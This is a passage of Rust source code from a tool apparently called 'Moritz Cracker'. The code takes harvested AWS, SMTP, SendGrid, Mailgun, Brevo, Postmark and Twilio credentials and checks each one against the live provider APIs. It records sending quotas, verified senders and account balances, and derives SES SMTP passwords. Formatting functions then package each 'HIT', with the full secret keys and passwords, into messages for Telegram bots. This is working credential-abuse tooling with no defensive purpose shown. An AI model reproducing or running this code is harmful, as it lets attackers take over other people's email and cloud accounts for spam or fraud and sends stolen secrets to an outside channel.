    let quota_str = xml_field(&text, "Max24HourSend");
    if quota_str.is_empty() {
        return None;
    }
    let quota: f64 = quota_str.parse().unwrap_or(0.0);
    if quota <= 0.0 {
        return None;
    }
    
    // Récupérer sent_24h
    let sent_str = xml_field(&text, "SentLast24Hours");
    let sent_24h: f64 = sent_str.parse().unwrap_or(0.0);
    
    // Pas de test d'envoi - quota > 0 = peut envoyer
    let can_send = true;

    // Lister les identités
    let mut senders = Vec::new();
    let mut next_token = String::new();
    for _ in 0..10 {
        let list_body = if next_token.is_empty() {
            "Action=ListIdentities&Version=2010-12-01&MaxItems=100".to_string()
        } else {
            format!(
                "Action=ListIdentities&Version=2010-12-01&MaxItems=100&NextToken={}",
                url_encode(&next_token)
            )
        };
        let list_req = aws_sign_request("POST", &host, "/", &list_body, "ses", region, ak, sk);
        let list_resp = match client.execute(list_req).await {
            Ok(r) => r,
            Err(_) => break,
        };
        let list_text = match list_resp.text().await {
            Ok(t) => t,
            Err(_) => break,
        };
        let mut remaining = list_text.as_str();
        loop {
            if let Some(s) = remaining.find("<member>") {
                let s2 = s + 8;
                if let Some(e) = remaining[s2..].find("</member>") {
                    let m = remaining[s2..s2 + e].to_string();
                    if !m.is_empty() {
                        senders.push(m);
                    }
                    remaining = &remaining[s2 + e + 9..];
                } else {
                    break;
                }
            } else {
                break;
            }
        }
        let nt = xml_field(&list_text, "NextToken");
        if nt.is_empty() {
            break;
        }
        next_token = nt;
    }

    Some(SesRegionInfo {
        region: region.to_string(),
        quota: quota as i64,
        can_send,
        sent_24h,
        senders,
    })
}

fn url_encode(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for b in s.bytes() {
        match b {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => out.push(b as char),
            _ => out.push_str(&format!("%{:02X}", b)),
        }
    }
    out
}

// ─────────────────────────────────────────────────────────────
//  SMTP VALIDATOR
// ─────────────────────────────────────────────────────────────

struct SmtpResult {
    valid: bool,
    error_reason: String,
}

async fn validate_smtp(host: &str, port: &str, user: &str, pass: &str) -> SmtpResult {
    use lettre::transport::smtp::authentication::Credentials;
    use lettre::{AsyncSmtpTransport, Tokio1Executor};

    let port_num: u16 = port.parse().unwrap_or(587);
    let creds = Credentials::new(user.to_string(), pass.to_string());

    // Test connexion SMTP uniquement (pas de test d'envoi)
    let primary = if port_num == 465 {
        AsyncSmtpTransport::<Tokio1Executor>::relay(host)
            .map(|b| b.port(port_num).credentials(creds.clone()).build::<Tokio1Executor>())
    } else {
        AsyncSmtpTransport::<Tokio1Executor>::starttls_relay(host)
            .map(|b| b.port(port_num).credentials(creds.clone()).build::<Tokio1Executor>())
    };

    if let Ok(t) = primary {
        match t.test_connection().await {
            Ok(true) => return SmtpResult { valid: true, error_reason: String::new() },
            Ok(false) => return SmtpResult { valid: false, error_reason: "Connection test failed".into() },
            Err(e) => {
                // Capturer l'erreur réelle
                let err_str = format!("{}", e);
                if err_str.contains("authentication") || err_str.contains("Authentication") {
                    return SmtpResult { valid: false, error_reason: "Authentication failed - Invalid credentials".into() };
                } else if err_str.contains("timed out") || err_str.contains("timeout") {
                    return SmtpResult { valid: false, error_reason: "Connection timeout".into() };
                } else if err_str.contains("refused") || err_str.contains("Refused") {
                    return SmtpResult { valid: false, error_reason: "Connection refused - Host unreachable".into() };
                } else if err_str.contains("TLS") || err_str.contains("tls") {
                    return SmtpResult { valid: false, error_reason: "TLS/SSL handshake failed".into() };
                } else {
                    return SmtpResult { valid: false, error_reason: format!("Connection error: {}", err_str.chars().take(100).collect::<String>()) };
                }
            }
        }
    }

    // Fallback: essayer l'autre mode
    let fb = if port_num == 465 {
        AsyncSmtpTransport::<Tokio1Executor>::starttls_relay(host)
            .map(|b| b.port(port_num).credentials(creds.clone()).build::<Tokio1Executor>())
    } else {
        AsyncSmtpTransport::<Tokio1Executor>::relay(host)
            .map(|b| b.port(port_num).credentials(creds).build::<Tokio1Executor>())
    };

    if let Ok(t) = fb {
        match t.test_connection().await {
            Ok(true) => return SmtpResult { valid: true, error_reason: String::new() },
            Err(e) => {
                let err_str = format!("{}", e);
                if err_str.contains("authentication") || err_str.contains("Authentication") {
                    return SmtpResult { valid: false, error_reason: "Authentication failed - Invalid credentials".into() };
                }
                return SmtpResult { valid: false, error_reason: format!("Connection error: {}", err_str.chars().take(100).collect::<String>()) };
            }
            _ => {}
        }
    }

    SmtpResult { valid: false, error_reason: "Failed to establish SMTP connection".into() }
}

// ─────────────────────────────────────────────────────────────
//  API VALIDATORS
// ─────────────────────────────────────────────────────────────

struct SendGridResult {
    valid: bool,
    can_send: bool,
    account_type: String,
    quota_total: String,
    quota_remain: String,
    email_froms: Vec<String>,
    error_reason: String,
}

async fn validate_sendgrid(client: &Client, api_key: &str) -> SendGridResult {
    let mut res = SendGridResult {
        valid: false,
        can_send: false,
        account_type: String::new(),
        quota_total: "0".to_string(),
        quota_remain: "0".to_string(),
        email_froms: Vec::new(),
        error_reason: String::new(),
    };

    // Check 1: Valider la clé
    let resp = client
        .get("https://api.sendgrid.com/v3/user/account")
        .header("Authorization", format!("Bearer {}", api_key))
        .send()
        .await;
    match resp {
        Ok(r) => {
            let status = r.status().as_u16();
            if status == 200 {
                res.valid = true;
                if let Ok(v) = r.json::<serde_json::Value>().await {
                    res.account_type = v["type"].as_str().unwrap_or("").into();
                }
            } else if status == 401 {
                res.error_reason = "Invalid API Key - Authentication failed (401)".into();
                return res;
            } else if status == 403 {
                res.error_reason = "Access forbidden - API key lacks permissions (403)".into();
                return res;
            } else {
                res.error_reason = format!("API error: HTTP {}", status);
                return res;
            }
        }
        Err(e) => {
            res.error_reason = format!("Connection error: {}", e.to_string().chars().take(100).collect::<String>());
            return res;
        }
    }

    // Check 2: Récupérer quota
    if let Ok(r) = client
        .get("https://api.sendgrid.com/v3/user/credits")
        .header("Authorization", format!("Bearer {}", api_key))
        .send()
        .await
    {
        if let Ok(v) = r.json::<serde_json::Value>().await {
            let total = v["total"].as_f64().unwrap_or(0.0);
            let remain = v["remain"].as_f64().unwrap_or(0.0);
            
            if total <= 0.0 {
                res.quota_total = "unlimited".to_string();
                res.quota_remain = "unlimited".to_string();
            } else {
                res.quota_total = fmt_int(total as i64);
                res.quota_remain = fmt_int(remain as i64);
            }
        }
    }

    // Pas de test d'envoi - on considère que si la clé est valide, l'envoi est possible
    res.can_send = true;

    // Récupérer verified senders
    if let Ok(r) = client
        .get("https://api.sendgrid.com/v3/verified_senders")
        .header("Authorization", format!("Bearer {}", api_key))
        .send()
        .await
    {
        if let Ok(v) = r.json::<serde_json::Value>().await {
            if let Some(arr) = v["results"].as_array() {
                for it in arr {
                    if let Some(e) = it["from_email"].as_str() {
                        res.email_froms.push(e.into());
                    }
                }
            }
        }
    }

    res
}

struct MailgunResult {
    valid: bool,
    can_send: bool,
    quota: String,
    domains: Vec<String>,
}

async fn validate_mailgun(client: &Client, api_key: &str) -> MailgunResult {
    let mut res = MailgunResult {
        valid: false,
        can_send: false,
        quota: "unlimited".to_string(),
        domains: Vec::new(),
    };

    // Check 1: Valider et récupérer domaines
    let resp = client
        .get("https://api.mailgun.net/v3/domains")
        .basic_auth("api", Some(api_key))
        .send()
        .await;
    if let Ok(r) = resp {
        if r.status().as_u16() == 200 {
            res.valid = true;
            if let Ok(v) = r.json::<serde_json::Value>().await {
                if let Some(items) = v["items"].as_array() {
                    for it in items {
                        if let Some(n) = it["name"].as_str() {
                            res.domains.push(n.into());
                        }
                    }
                }
            }
        }
    }

    if !res.valid || res.domains.is_empty() {
        return res;
    }

    // Pas de test d'envoi - clé valide = peut envoyer
    res.can_send = true;

    // Mailgun n'a généralement pas de quota API visible, considéré comme unlimited
    res.quota = "unlimited".to_string();

    res
}

struct BrevoResult {
    valid: bool,
    can_send: bool,
    email: String,
    company: String,
    quota: String,
}

async fn validate_brevo(client: &Client, api_key: &str) -> BrevoResult {
    let mut res = BrevoResult {
        valid: false,
        can_send: false,
        email: String::new(),
        company: String::new(),
        quota: "0".to_string(),
    };

    // Check 1: Valider et récupérer infos compte
    if let Ok(r) = client
        .get("https://api.brevo.com/v3/account")
        .header("api-key", api_key)
        .header("Accept", "application/json")
        .send()
        .await
    {
        if r.status().as_u16() == 200 {
            res.valid = true;
            if let Ok(v) = r.json::<serde_json::Value>().await {
                res.email = v["email"].as_str().unwrap_or("").into();
                res.company = v["companyName"].as_str().unwrap_or("").into();
                
                // Quota
                if let Some(plans) = v["plan"].as_array() {
                    if let Some(p) = plans.first() {
                        let credits = p["credits"].as_f64().unwrap_or(0.0);
                        if credits <= 0.0 {
                            res.quota = "unlimited".to_string();
                        } else {
                            res.quota = fmt_int(credits as i64);
                        }
                    }
                }
            }
        }
    }

    if !res.valid {
        return res;
    }

    // Pas de test d'envoi - clé valide = peut envoyer
    res.can_send = true;

    res
}

struct PostmarkResult {
    valid: bool,
    can_send: bool,
    server_name: String,
    quota: String,
}

async fn validate_postmark(client: &Client, token: &str) -> PostmarkResult {
    let mut res = PostmarkResult {
        valid: false,
        can_send: false,
        server_name: String::new(),
        quota: "unlimited".to_string(),
    };

    // Check 1: Valider
    if let Ok(r) = client
        .get("https://api.postmarkapp.com/server")
        .header("X-Postmark-Server-Token", token)
        .header("Accept", "application/json")
        .send()
        .await
    {
        if r.status().as_u16() == 200 {
            res.valid = true;
            if let Ok(v) = r.json::<serde_json::Value>().await {
                res.server_name = v["Name"].as_str().unwrap_or("").into();
            }
        }
    }

    if !res.valid {
        return res;
    }

    // Pas de test d'envoi - token valide = peut envoyer
    res.can_send = true;

    // Postmark généralement sans quota API visible
    res.quota = "unlimited".to_string();

    res
}

struct TwilioResult {
    valid: bool,
    name: String,
    balance: String,
}

async fn validate_twilio(client: &Client, sid: &str, token: &str) -> TwilioResult {
    let mut res = TwilioResult {
        valid: false,
        name: String::new(),
        balance: String::new(),
    };

    let url = format!("https://api.twilio.com/2010-04-01/Accounts/{}.json", sid);
    if let Ok(r) = client.get(&url).basic_auth(sid, Some(token)).send().await {
        if r.status().as_u16() == 200 {
            res.valid = true;
            if let Ok(v) = r.json::<serde_json::Value>().await {
                res.name = v["friendly_name"].as_str().unwrap_or("").into();
            }
        } else {
            return res;
        }
    } else {
        return res;
    }

    let bal_url = format!("https://api.twilio.com/2010-04-01/Accounts/{}/Balance.json", sid);
    if let Ok(r) = client.get(&bal_url).basic_auth(sid, Some(token)).send().await {
        if let Ok(v) = r.json::<serde_json::Value>().await {
            let b = v["balance"].as_str().unwrap_or("0");
            let c = v["currency"].as_str().unwrap_or("");
            res.balance = format!("{} {}", b, c);
        }
    }

    res
}

// ─────────────────────────────────────────────────────────────
//  TELEGRAM FORMATTERS
// ─────────────────────────────────────────────────────────────

fn fmt_aws(hit_id: i64, ak: &str, sk: &str, r: &AwsResult, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    
    if r.ses_enabled {
        b.push_str(&format!("🟢 <b>HIT ID: #{}</b>\n", hit_id));
        b.push_str("🟢 <b>VALID AWS SES CREDENTIALS</b> 🟢\n\n");
        b.push_str(&format!("🔑 <b>Access Key:</b>\n<code>{}</code>\n\n", escape_html(ak)));
        b.push_str(&format!("🔒 <b>Secret Key:</b>\n<code>{}</code>\n\n", escape_html(sk)));
        b.push_str(&format!("🏢 <b>Account ID:</b> {}\n", escape_html(&r.account_id)));
        b.push_str(&format!("👤 <b>User ID:</b> {}\n", escape_html(&r.user_id)));
        b.push_str(&format!("📛 <b>ARN:</b> {}\n", escape_html(&r.user_arn)));
        b.push_str(&format!("🌍 <b>Region:</b> {}\n\n", escape_html(&r.region)));
        
        // Quota avec format amélioré
        b.push_str("📊 <b>QUOTAS:</b>\n");
        b.push_str(&format!("   📧 <b>Max 24h:</b> {} emails\n", escape_html(&r.ses_quota_max_24h)));
        b.push_str(&format!("   📮 <b>Sent 24h:</b> {} emails\n", escape_html(&r.ses_quota_sent_24h)));
        b.push_str(&format!("   🌍 <b>Régions actives:</b> {}\n", r.ses_regions.len()));
        b.push_str(&format!("   📬 <b>Senders vérifiés:</b> {}\n\n", r.ses_verified_count));
        
        // Can send status
        if r.can_send {
            b.push_str("✅ <b>Can Send:</b> YES\n\n");
        } else {
            b.push_str("⚠️ <b>Can Send:</b> Needs verification\n\n");
        }

        let smtp_only = r.ses_regions.iter().all(|reg| reg.quota == 0)
            && r.ses_regions.iter().any(|reg| {
                reg.senders.iter().any(|s| s.contains("SMTP-only"))
            });

        if smtp_only {
            b.push_str("⚙️ <b>Access Mode:</b> SMTP-only (API access denied)\n\n");
            b.push_str("📮 <b>SES SMTP Ready:</b>\n");
            for reg in &r.ses_regions {
                b.push_str(&format!("   🖥️ <code>email-smtp.{}.amazonaws.com:587</code>\n", escape_html(&reg.region)));
                b.push_str(&format!("   👤 User: <code>{}</code>\n", escape_html(ak)));
                let pw = derive_ses_smtp_password(sk, &reg.region);
                b.push_str(&format!("   🔑 Pass: <code>{}</code>\n", escape_html(&pw)));
            }
            b.push_str("\n✅ <b>Status:</b> ✅ USABLE via SMTP\n");
        } else {
            b.push_str("🌍 <b>DÉTAIL PAR RÉGION:</b>");
            for reg in &r.ses_regions {
                b.push_str(&format!("\n\n🔘 <b>{}</b>\n", escape_html(&reg.region)));
                if reg.quota > 0 {
                    b.push_str(&format!("   📊 Quota: {} emails/day\n", fmt_int(reg.quota)));
                    b.push_str(&format!("   📮 Sent: {:.0} emails\n", reg.sent_24h));
                } else {
                    b.push_str("   📊 Quota: unlimited\n");
                }
                b.push_str(&format!("   📬 Senders: {}", reg.senders.len()));
                for (i, s) in reg.senders.iter().enumerate() {
                    if i >= 5 {
                        b.push_str(&format!("\n      ... +{} more", reg.senders.len() - 5));
                        break;
                    }
                    b.push_str(&format!("\n      📧 <code>{}</code>", escape_html(s)));
                }
            }
            b.push_str("\n\n✅ <b>Status:</b> ✅ Full Access\n");
        }
    } else {
        b.push_str(&format!("🟠 <b>HIT ID: #{}</b>\n", hit_id));
        b.push_str("🟠 <b>VALID AWS — SES NOT USABLE</b> 🟠\n\n");
        b.push_str(&format!("🔑 <b>Access Key:</b>\n<code>{}</code>\n\n", escape_html(ak)));
        b.push_str(&format!("🔒 <b>Secret Key:</b>\n<code>{}</code>\n\n", escape_html(sk)));
        b.push_str(&format!("🏢 <b>Account ID:</b> {}\n", escape_html(&r.account_id)));
        if !r.user_arn.is_empty() {
            b.push_str(&format!("📛 <b>ARN:</b> {}\n", escape_html(&r.user_arn)));
        }
        if !r.region.is_empty() {
            b.push_str(&format!("🌍 <b>Region:</b> {}\n", escape_html(&r.region)));
        }
        b.push_str("\n⚠️ <b>Meaning:</b> creds authenticate to AWS but:\n");
        b.push_str("   • SES API returned nothing on 17 regions\n");
        b.push_str("   • SES SMTP auth also failed\n");
        b.push_str("   → SES not activated OR account paused\n");
        b.push_str("   → Other AWS services may still work\n");
    }

    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

#[allow(dead_code)]
fn fmt_aws_partial(hit_id: i64, ak: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🟠 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🟠 <b>AWS ACCESS KEY (NO SECRET)</b> 🟠\n\n");
    b.push_str(&format!("🔑 <b>Access Key:</b>\n<code>{}</code>\n\n", escape_html(ak)));
    if !source.is_empty() {
        b.push_str(&format!("🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_smtp(hit_id: i64, host: &str, port: &str, user: &str, pass: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🟢 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🟢 <b>VALID SMTP</b> 🟢\n\n");
    b.push_str(&format!("🖥️ <b>Host:</b> <code>{}</code>\n", escape_html(host)));
    b.push_str(&format!("🔌 <b>Port:</b> <code>{}</code>\n", escape_html(port)));
    b.push_str(&format!("👤 <b>User:</b> <code>{}</code>\n", escape_html(user)));
    b.push_str(&format!("🔑 <b>Pass:</b> <code>{}</code>\n", escape_html(pass)));
    
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_sendgrid(hit_id: i64, key: &str, r: &SendGridResult, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🟢 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🟢 <b>VALID SENDGRID</b> 🟢\n\n");
    b.push_str(&format!("🔑 <b>API Key:</b>\n<code>{}</code>\n\n", escape_html(key)));
    
    if !r.account_type.is_empty() {
        b.push_str(&format!("💼 <b>Type:</b> {}\n", escape_html(&r.account_type)));
    }
    
    // Quota
    b.push_str(&format!("📊 <b>Quota:</b> {} emails\n", escape_html(&r.quota_total)));
    if r.quota_total != "unlimited" {
        b.push_str(&format!("   <b>Remaining:</b> {} emails\n", escape_html(&r.quota_remain)));
    }
    
    // Can send
    if r.can_send {
        b.push_str("✅ <b>Can Send:</b> YES\n");
    } else {
        b.push_str("⚠️ <b>Can Send:</b> Needs verification\n");
    }
    
    if !r.email_froms.is_empty() {
        b.push_str(&format!("\n📮 <b>Verified ({}):</b>", r.email_froms.len()));
        for (i, e) in r.email_froms.iter().enumerate() {
            if i >= 10 {
                break;
            }
            b.push_str(&format!("\n   📧 <code>{}</code>", escape_html(e)));
        }
    }
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_mailgun(hit_id: i64, key: &str, r: &MailgunResult, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🟢 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🟢 <b>VALID MAILGUN</b> 🟢\n\n");
    b.push_str(&format!("🔑 <b>API Key:</b>\n<code>{}</code>\n\n", escape_html(key)));
    
    // Quota
    b.push_str(&format!("📊 <b>Quota:</b> {} emails\n", escape_html(&r.quota)));
    
    // Can send
    if r.can_send {
        b.push_str("✅ <b>Can Send:</b> YES\n");
    } else {
        b.push_str("⚠️ <b>Can Send:</b> Needs verification\n");
    }
    
    if !r.domains.is_empty() {
        b.push_str(&format!("\n🌐 <b>Domains ({}):</b>\n", r.domains.len()));
        for d in &r.domains {
            b.push_str(&format!("   📧 <code>{}</code>\n", escape_html(d)));
        }
    }
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_brevo(hit_id: i64, key: &str, r: &BrevoResult, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🟢 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🟢 <b>VALID BREVO</b> 🟢\n\n");
    b.push_str(&format!("🔑 <b>API Key:</b>\n<code>{}</code>\n\n", escape_html(key)));
    
    if !r.email.is_empty() {
        b.push_str(&format!("📧 <b>Email:</b> {}\n", escape_html(&r.email)));
    }
    if !r.company.is_empty() {
        b.push_str(&format!("🏢 <b>Company:</b> {}\n", escape_html(&r.company)));
    }
    
    // Quota
    b.push_str(&format!("📊 <b>Quota:</b> {} emails/day\n", escape_html(&r.quota)));
    
    // Can send
    if r.can_send {
        b.push_str("✅ <b>Can Send:</b> YES\n");
    } else {
        b.push_str("⚠️ <b>Can Send:</b> Needs verification\n");
    }
    
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_postmark(hit_id: i64, token: &str, r: &PostmarkResult, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🟢 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🟢 <b>VALID POSTMARK</b> 🟢\n\n");
    b.push_str(&format!("🔑 <b>Token:</b>\n<code>{}</code>\n\n", escape_html(token)));
    
    if !r.server_name.is_empty() {
        b.push_str(&format!("🖥️ <b>Server:</b> {}\n", escape_html(&r.server_name)));
    }
    
    // Quota
    b.push_str(&format!("📊 <b>Quota:</b> {} emails\n", escape_html(&r.quota)));
    
    // Can send
    if r.can_send {
        b.push_str("✅ <b>Can Send:</b> YES\n");
    } else {
        b.push_str("⚠️ <b>Can Send:</b> Needs verification\n");
    }
    
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_twilio(hit_id: i64, sid: &str, token: &str, r: &TwilioResult, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🟢 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🟢 <b>VALID TWILIO</b> 🟢\n\n");
    b.push_str(&format!("🆔 <b>SID:</b> <code>{}</code>\n", escape_html(sid)));
    b.push_str(&format!("🔑 <b>Token:</b> <code>{}</code>\n", escape_html(token)));
    if !r.name.is_empty() {
        b.push_str(&format!("📛 <b>Name:</b> {}\n", escape_html(&r.name)));
    }
    if !r.balance.is_empty() {
        b.push_str(&format!("💰 <b>Balance:</b> {}\n", escape_html(&r.balance)));
    }
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

// ─────────────────────────────────────────────────────────────
//  INVALID FORMATTERS (pour bot INVALID)
// ─────────────────────────────────────────────────────────────

#[allow(dead_code)]
fn fmt_aws_invalid(hit_id: i64, ak: &str, sk: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🔴 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🔴 <b>INVALID AWS</b> 🔴\n\n");
    b.push_str(&format!("🔑 <b>Access Key:</b>\n<code>{}</code>\n\n", escape_html(ak)));
    b.push_str(&format!("🔒 <b>Secret Key:</b>\n<code>{}</code>\n\n", escape_html(sk)));
    b.push_str("❌ <b>Status:</b> Validation failed\n");
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_aws_invalid_with_reason(hit_id: i64, ak: &str, sk: &str, reason: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🔴 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🔴 <b>INVALID AWS</b> 🔴\n\n");
    b.push_str(&format!("🔑 <b>Access Key:</b>\n<code>{}</code>\n\n", escape_html(ak)));
    b.push_str(&format!("🔒 <b>Secret Key:</b>\n<code>{}</code>\n\n", escape_html(sk)));
    b.push_str(&format!("❌ <b>Status:</b> {}\n", escape_html(reason)));
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

#[allow(dead_code)]
fn fmt_smtp_invalid(hit_id: i64, host: &str, port: &str, user: &str, pass: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🔴 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🔴 <b>INVALID SMTP</b> 🔴\n\n");
    b.push_str(&format!("🖥️ <b>Host:</b> <code>{}</code>\n", escape_html(host)));
    b.push_str(&format!("🔌 <b>Port:</b> <code>{}</code>\n", escape_html(port)));
    b.push_str(&format!("👤 <b>User:</b> <code>{}</code>\n", escape_html(user)));
    b.push_str(&format!("🔑 <b>Pass:</b> <code>{}</code>\n", escape_html(pass)));
    b.push_str("\n❌ <b>Status:</b> Validation failed\n");
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

#[allow(dead_code)]
fn fmt_sendgrid_invalid(hit_id: i64, key: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🔴 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🔴 <b>INVALID SENDGRID</b> 🔴\n\n");
    b.push_str(&format!("🔑 <b>API Key:</b>\n<code>{}</code>\n\n", escape_html(key)));
    b.push_str("❌ <b>Status:</b> Validation failed\n");
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_sendgrid_invalid_with_reason(hit_id: i64, key: &str, reason: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🔴 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🔴 <b>INVALID SENDGRID</b> 🔴\n\n");
    b.push_str(&format!("🔑 <b>API Key:</b>\n<code>{}</code>\n\n", escape_html(key)));
    b.push_str(&format!("❌ <b>Status:</b> {}\n", escape_html(reason)));
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_smtp_invalid_with_reason(hit_id: i64, host: &str, port: &str, user: &str, pass: &str, reason: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🔴 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🔴 <b>INVALID SMTP</b> 🔴\n\n");
    b.push_str(&format!("🌐 <b>Host:</b> <code>{}</code>\n", escape_html(host)));
    b.push_str(&format!("🔌 <b>Port:</b> <code>{}</code>\n", escape_html(port)));
    b.push_str(&format!("👤 <b>Username:</b> <code>{}</code>\n", escape_html(user)));
    b.push_str(&format!("🔑 <b>Password:</b> <code>{}</code>\n\n", escape_html(pass)));
    b.push_str(&format!("❌ <b>Status:</b> {}\n", escape_html(reason)));
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_sendgrid_smtp_invalid_with_reason(hit_id: i64, host: &str, port: &str, user: &str, pass: &str, reason: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🔴 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🔴 <b>INVALID SENDGRID SMTP</b> 🔴\n\n");
    b.push_str(&format!("🌐 <b>Host:</b> <code>{}</code>\n", escape_html(host)));
    b.push_str(&format!("🔌 <b>Port:</b> <code>{}</code>\n", escape_html(port)));
    b.push_str(&format!("👤 <b>Username:</b> <code>{}</code>\n", escape_html(user)));
    b.push_str(&format!("🔑 <b>Password:</b> <code>{}</code>\n\n", escape_html(pass)));
    b.push_str(&format!("❌ <b>Status:</b> {}\n", escape_html(reason)));
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_sendgrid_smtp(hit_id: i64, host: &str, port: &str, user: &str, pass: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🟢 <b>HIT ID: #{}</b>\n", fmt_int(hit_id)));
    b.push_str("🟢 <b>VALID SENDGRID SMTP</b> 🟢\n\n");
    b.push_str(&format!("🌐 <b>Host:</b> <code>{}</code>\n", escape_html(host)));
    b.push_str(&format!("🔌 <b>Port:</b> <code>{}</code>\n", escape_html(port)));
    b.push_str(&format!("👤 <b>Username:</b> <code>{}</code>\n", escape_html(user)));
    b.push_str(&format!("🔑 <b>Password:</b> <code>{}</code>\n\n", escape_html(pass)));
    b.push_str("✅ <b>Status:</b> SMTP Authentication Successful\n");
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", escape_html(source)));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

#[allow(dead_code)]
fn fmt_sendgrid_smtp_invalid(hit_id: i64, host: &str, port: &str, user: &str, pass: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🔴 <b>HIT ID: #{}</b>\n", hit_id));
